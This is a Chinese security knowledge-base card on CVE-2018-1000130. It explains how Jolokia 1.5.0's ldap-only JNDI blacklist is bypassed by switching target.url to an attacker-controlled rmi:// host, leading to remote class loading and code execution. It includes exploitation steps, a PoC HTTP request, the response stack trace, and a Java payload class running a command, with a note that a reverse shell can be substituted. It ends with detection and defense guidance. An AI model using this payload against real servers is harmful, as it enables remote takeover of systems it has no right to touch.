---
id: web-java-component-jolokia-proxy-jndi-ldap-blacklist-rmi-bypass
title: 'Jolokia 1.5.0 代理 target.url 的 JNDI 注入补丁绕过：默认黑名单只拦 service:jmx:rmi:///jndi/ldap: 前缀，改用 rmi:// 协议经 JRMP Reference 远程类加载仍 RCE（CVE-2018-1000130）'
type: scenario
domain: web
path: web/java/component
technique: jolokia-proxy-jndi-ldap-blacklist-rmi-bypass
tags:
- web
- java
- jolokia
- jmx
- jndi
- jndi-injection
- rmi
- blacklist-bypass
- protocol-bypass
- cve-2018-1000130
- rce
cve:
- CVE-2018-1000130
severity: critical
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1469
  verified_at: '2026-12-21T10:48:37+08:00'
  notes: 已对照原文与 12 张截图核对；1.5.0 黑名单 extractBlackList 仅 "service:jmx:rmi:///jndi/ldap:.*"、rmi:// 协议绕过、JRMP Reference 远程类加载、ClassCastException 栈特征与截图一致，后续 commit 2f180cd 收紧为 "service:jmx:rmi:///jndi:.*" 与截图 diff 一致；1.3.7 与 1.5.0 仅为复现部署的 war 包测试环境版本，原文未明确写受影响版本（影响节为商业发行版受影响包状态表），affected_versions 已清除；dedup 复核：库内同 CVE 卡为 1.4.0 及以下 ldap 路线，本卡为 1.5.0 补丁黑名单协议替换绕过，属补丁绕过变体，保留
url: /docs/web/java/component/web-java-component-jolokia-proxy-jndi-ldap-blacklist-rmi-bypass/
draft: false
kb_aliases:
- Jolokia JNDI 黑名单绕过
- Jolokia 1.5.0 JNDI 注入绕过
- CVE-2018-1000130 补丁绕过
- Jolokia target.url rmi 协议绕过
- service:jmx:rmi:///jndi/rmi:// 绕过 ldap 黑名单
- target.url JNDI 协议替换绕过
- Jolokia proxy JNDI rmi bypass
---

## 一句话结论

Jolokia 对 CVE-2018-1000130 的修复（1.5.0）只用一条正则把 `service:jmx:rmi:///jndi/ldap:` 前缀拉黑（`Jsr160RequestDispatcher.extractBlackList` 返回 `service:jmx:rmi:///jndi/ldap:.*`）；把代理请求 JSON 的 `target.url` 从 ldap 换成 rmi（如 `service:jmx:rmi:///jndi/rmi://<attacker>:1999/Object`）即可绕过，服务端仍会走 `RMIConnector.findRMIServerJNDI → InitialContext.lookup`，被攻击者 RMI/JRMP 服务返回的 Reference 触发远程类加载并执行任意代码——原文在 jolokia-war-1.5.0 上同样成功弹出计算器；后续 commit 才把黑名单收紧为 `service:jmx:rmi:///jndi:.*`。

## 原理

- 补丁里的黑名单：Jolokia 的 jsr160 代理模块 `Jsr160RequestDispatcher` 用 `extractBlackList(Configuration)` 给默认黑名单，修复版只是 `Collections.singleton("service:jmx:rmi:///jndi/ldap:.*")`。代理请求的 `target.url` 命中该模式就被拒（SecurityException），不命中则交给 JMXConnector/RMIConnector 去连接。
- 正则以字面量 `service:jmx:rmi:///jndi/ldap:` 开头，只堵 LDAP 一种 JNDI 协议；而 JNDI 远程类加载的 SPI 协议不止 LDAP——原文引用的 JNDI Remote Class Loading 对照表列出 RMI、LDAP、CORBA 三种（RMI 需 `java.rmi.server.useCodebaseOnly=false`，LDAP 需 `com.sun.jndi.ldap.object.trustURLCodebase=true`，Naming Manager 不受 SecurityManager 约束）。因此「补丁后仍能用其它 JNDI 协议打进来」。
- rmi 绕过：`service:jmx:rmi:///jndi/rmi://<attacker>:1999/Object` 不含 `/jndi/ldap:`，不匹配黑名单。Jolokia 把 `target.url` 交给 `RMIConnector.connect()`；`JMXServiceURL` 的 urlPath 以 `/jndi/` 开头时走 `findRMIServerJNDI`，对 `rmi://<attacker>:1999/Object` 执行 `new InitialContext(env).lookup(...)` → `RegistryContext.lookup` → `RegistryContext.decodeObject`（原文响应栈：`RMIConnector.connect` ← `RMIConnector.findRMIServerJNDI(RMIConnector.java:1955)` ← `InitialContext.lookup(InitialContext.java:417)` ← `GenericURLContext.lookup` ← `RegistryContext.lookup(RegistryContext.java:138)` ← `RegistryContext.decodeObject(RegistryContext.java:507)`）。
- 远程类加载执行：攻击者 JRMP/RMI 服务对 `Object` 的 lookup 返回 Reference（`javaClassName=ExportObject`、`javaCodeBase=http://<attacker>/`、`javaFactory=ExportObject`），`decodeObject` 把它交给 NamingManager 处理，从 HTTP codebase 下载并实例化 `ExportObject`，构造器里的命令（原文演示为弹出计算器）随即执行。RMI 通道的远程类加载要求 `com.sun.jndi.rmi.object.trustURLCodebase=true`（JDK 8u121 起默认 false）；原文未标注 JNDI 复现所用 JDK 版本，复现栈显示 ExportObject 已被加载，说明该环境允许 codebase。
- 「利用成功但响应报错」：payload 类没有实现 `javax.naming.spi.ObjectFactory`，实例化后强转失败抛 `ClassCastException: ExportObject cannot be cast to javax.naming.spi.ObjectFactory`，被包成 NamingException → `IOException: Failed to retrieve RMIServer stub`，以 HTTP 200 + stacktrace 响应体返回；由于代码在强转之前已经执行，计算器照样弹出（原文图 03/04 就是同一次 POST 的弹窗与响应）。这段异常栈反而成了攻击成功的特征。
- 后续修复：原文引用的 commit（2f180cd，「Narrow down default blacklist to be even more restrictive」）把 `extractBlackList` 的返回值从 `service:jmx:rmi:///jndi/ldap:.*` 改成 `service:jmx:rmi:///jndi:.*`——把整个 `/jndi/` 路径前缀（rmi、ldap 等全部 JNDI 协议）一并拉黑。

## 触发条件

- Jolokia 处于「只拉黑 ldap 前缀」的版本：原文实测部署包为 jolokia-war-1.5.0（未打补丁的 jolokia-war-1.3.7 用同一 rmi 载荷也能直接打）。
- Jolokia 代理端点（jsr160 / 代理请求功能）对外可达且未配置认证。
- 目标 JVM 允许该协议下的 JNDI 远程类加载：RMI 通道需 `com.sun.jndi.rmi.object.trustURLCodebase=true`（JDK 8u121 之前默认开启；高版本 JDK 需换本地工厂/反序列化等绕过）。
- 攻击者可搭建 JRMP/RMI 服务（原文用 1999 端口）和 HTTP 类服务器，目标可出网访问。

## 利用步骤

1. 起恶意 JRMP/RMI 服务（原文 1999 端口）：对被 lookup 的名称 `Object` 返回 Reference，`javaCodeBase` 指向攻击者 HTTP，`javaFactory`/`javaClassName`=ExportObject；HTTP 上放编译好的 ExportObject.class（构造器里执行命令，原文演示弹计算器）。
2. 向 Jolokia 代理端点 POST 代理请求 JSON，`target.url` 填 `service:jmx:rmi:///jndi/rmi://<attacker>:1999/Object`（`user`/`password` 可随意填）。
3. Jolokia 侧黑名单 `service:jmx:rmi:///jndi/ldap:.*` 不匹配 → `RMIConnector.connect` → `findRMIServerJNDI` → `InitialContext.lookup("rmi://<attacker>:1999/Object")` → `RegistryContext.decodeObject` → 下载并实例化 ExportObject → 命令执行。
4. 验证：响应 HTTP 200，响应体 JSON 的 `stacktrace` 字段含 `Failed to retrieve RMIServer stub ... ClassCastException: ExportObject cannot be cast to javax.naming.spi.ObjectFactory` 以及 `RegistryContext.decodeObject`、`RMIConnector.findRMIServerJNDI` 栈帧；同时计算器弹出（或收到回连）表示已执行。
5. 同一份 HTTP 请求对 /jolokia-war-1.3.7 与 /jolokia-war-1.5.0 分别验证「未修复基线」与「绕过补丁」。

## PoC

```http
POST /jolokia-war-1.5.0 HTTP/1.1
Host: 127.0.0.1:8080
Content-Type: application/json

{
    "type" : "read",
    "mbean" : "java.lang:type=Memory",
    "attribute" : "HeapMemoryUsage",
    "target" : {
        "url" : "service:jmx:rmi:///jndi/rmi://<attacker>:1999/Object",
        "user" : "jolokia",
        "password" : "s!cr!t"
    }
}
```

响应（关键字段，原文图 03/04）：

```json
{"request":{"mbean":"java.lang:type=Memory","attribute":"HeapMemoryUsage","type":"read","target":{"env":{"password":"s!cr!t","user":"jolokia"},"url":"service:jmx:rmi:///jndi/rmi://127.0.0.1:1999/Object"}},
 "stacktrace":"java.io.IOException: Failed to retrieve RMIServer stub: javax.naming.NamingException [Root exception is java.lang.ClassCastException: ExportObject cannot be cast to javax.naming.spi.ObjectFactory]\n\tat javax.management.remote.rmi.RMIConnector.connect(RMIConnector.java:369)\n\tat org.jolokia.jsr160.Jsr160RequestDispatcher.dispatchRequest(Jsr160RequestDispatcher.java:80)\n\t...\nCaused by: java.lang.ClassCastException: ExportObject cannot be cast to javax.naming.spi.ObjectFactory\n\tat com.sun.jndi.rmi.registry.RegistryContext.decodeObject(RegistryContext.java:507)\n\tat com.sun.jndi.rmi.registry.RegistryContext.lookup(RegistryContext.java:138)\n\t...\n\tat javax.naming.InitialContext.lookup(InitialContext.java:417)\n\t...\n\tat javax.management.remote.rmi.RMIConnector.findRMIServerJNDI(RMIConnector.java:1955)\n\t...", ...}
```

Payload 类示意（原文未给源码，仅由响应栈知其类名为 ExportObject）：

```java
public class ExportObject {
    public ExportObject() throws Exception {
        Runtime.getRuntime().exec("calc"); // 原文演示为弹出计算器；实战可换命令执行/反弹 shell
    }
}
```

## 变体与关联

- 同一 CVE 的原始利用（ldap referral + 远程 codebase 加载）见 [[web-java-component-jolokia-proxy-target-url-jndi-injection-rce]]；本卡是同一 sink 在 1.5.0 补丁上的协议替换绕过。
- 协议面：原文引用的 JNDI Remote Class Loading 表列 RMI / LDAP / CORBA 三种 SPI 协议，黑名单只写 ldap 前缀时其余协议（含 rmi）仍可用；后续 commit 2f180cd 改为 `service:jmx:rmi:///jndi:.*` 后才把 `/jndi/` 整体拉黑。
- 底层机制（JMXServiceURL 的 `/jndi/` 分支 → `InitialContext.lookup`）：[[web-java-deser-rmiconnector-jndi-findrmiserverjndi]]；同机制的其他组件入口：[[web-java-component-solr-cve-2019-0192-jmx-serviceurl-jndi-deserialization]]。
- 高版本 JDK 的 JNDI 绕过：[[web-java-deserialization-jndi-low-version-rmi-ldap-remote-codebase]]、[[web-java-deserialization-jndi-high-version-beanfactory-el]]、[[web-java-deserialization-jndi-tomcat-beanfactory-gadget-catalog]]、[[web-java-deserialization-jndi-ldap-javaserializeddata-deser]]。
- 同组件 Jolokia 的其他攻击面：[[web-java-component-karaf-jolokia-instance-mbean-javaopts-command-injection]]、[[web-java-component-activemq-jolokia-networkconnector-xbean-rce]]、[[web-java-framework-spring-actuator-jolokia-logback-reloadbyurl-jndi-rce]]。

## 检测与防御

- 检测：Jolokia 端点 POST 体出现 `"target"` 且 `url` 以 `service:jmx:` 开头、路径含 `/jndi/`（`rmi://`、`ldap://` 等）；响应体出现 `Failed to retrieve RMIServer stub`、`RegistryContext.decodeObject`、`cannot be cast to javax.naming.spi.ObjectFactory` 等栈特征；JVM 向陌生 RMI 端口（1999/1099 等）出站连接以及随后对 HTTP codebase 的 `GET /ExportObject.class`。
- 防御：升级到默认黑名单为 `service:jmx:rmi:///jndi:.*` 的版本（2f180cd 及之后）；代理端点加认证与来源限制；不需要代理功能时关闭；JDK 侧保持 trustURLCodebase=false（RMI 8u121+ 默认、LDAP 8u191+ 默认）；网络出站白名单。
